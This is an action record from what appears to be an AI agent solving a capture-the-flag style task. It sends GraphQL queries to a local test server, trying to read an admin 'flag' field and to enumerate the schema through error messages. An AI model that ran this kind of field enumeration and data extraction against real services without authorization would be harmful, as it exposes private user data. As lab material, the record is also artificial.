# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"t2_flag_field_probe","params":{"body":"{\"query\":\"query { users(search: \\\"{}\\\", options: \\\"{}\\\") { username email flag } }\"}","content-type":"application/json","method":"POST","save-packet":true,"timeout":10,"url":"http://127.0.0.1:5003/api/users"},"reason":"在 selection set 中请求 flag 字段（上一次报错未将 flag 列为非法字段），尝试读出 admin 的 flag","tool_name":"do_http_request"},{"identifier":"t2_field_discovery","params":{"body":"{\"query\":\"query { users(search: \\\"{}\\\", options: \\\"{}\\\") { username email flag domain secret id } }\"}","content-type":"application/json","method":"POST","save-packet":true,"timeout":10,"url":"http://127.0.0.1:5003/api/users"},"reason":"并行请求多个候选字段，用 GraphQL 报错枚举 UserType 上真实存在的字段","tool_name":"do_http_request"}],"identifier":"probe_flag_field"}
```

